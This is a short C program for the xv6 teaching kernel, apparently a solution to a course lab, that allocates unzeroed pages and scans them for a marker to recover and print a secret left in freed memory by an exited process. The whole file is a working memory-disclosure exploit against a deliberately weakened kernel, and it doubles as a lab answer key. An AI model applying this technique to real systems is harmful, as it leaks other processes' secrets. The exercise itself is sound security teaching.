#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int
main(int argc, char *argv[])
{
  // Allocate pages from the kernel freelist without zeroing (under LAB_SYSCALL)
  // and scan for the marker left behind by the exited `secret` process.
  // Note: kfree() overwrites the first 8 bytes of each freed page with the
  // freelist next pointer, so if `secret`'s buffer is page-aligned, "This may"
  // is overwritten while " help.\0" (at offset +8) and the secret (at +16)
  // remain intact.
  const int npages = 64;
  char *buf = sbrk(npages * PGSIZE);
  if(buf == (char*)-1)
    exit(1);

  const char marker[] = " help.";
  const int mlen = sizeof(marker); // includes trailing '\0' (7 bytes)
  int total = npages * PGSIZE;

  for(int i = 0; i + 16 < total; i++){
    if(memcmp(buf + i, marker, mlen) == 0){
      char *secret = buf + i + 8;
      if(secret[0] != '\0'){
        write(1, secret, 8);
        write(1, "\n", 1);
        exit(0);
      }
    }
  }

  exit(1);
}
